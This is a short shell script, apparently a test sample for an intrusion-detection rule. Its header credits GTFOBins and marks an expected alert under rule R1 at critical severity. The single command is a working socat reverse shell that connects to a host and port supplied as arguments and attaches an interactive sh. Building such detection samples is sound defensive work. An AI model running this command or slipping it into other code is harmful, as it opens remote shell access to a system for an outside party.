#!/bin/sh
# @file socat-nofork.sh
# @brief Socat connects and becomes sh on the connection.
# @author Santiago Caicedo
#
# source: GTFOBins, socat, reverse shell, with nofork
# mode: reverse-tcp
# needs: socat
# expect: alert
# rule: R1
# severity: critical

exec socat "TCP:$1:$2" EXEC:'sh -i',nofork
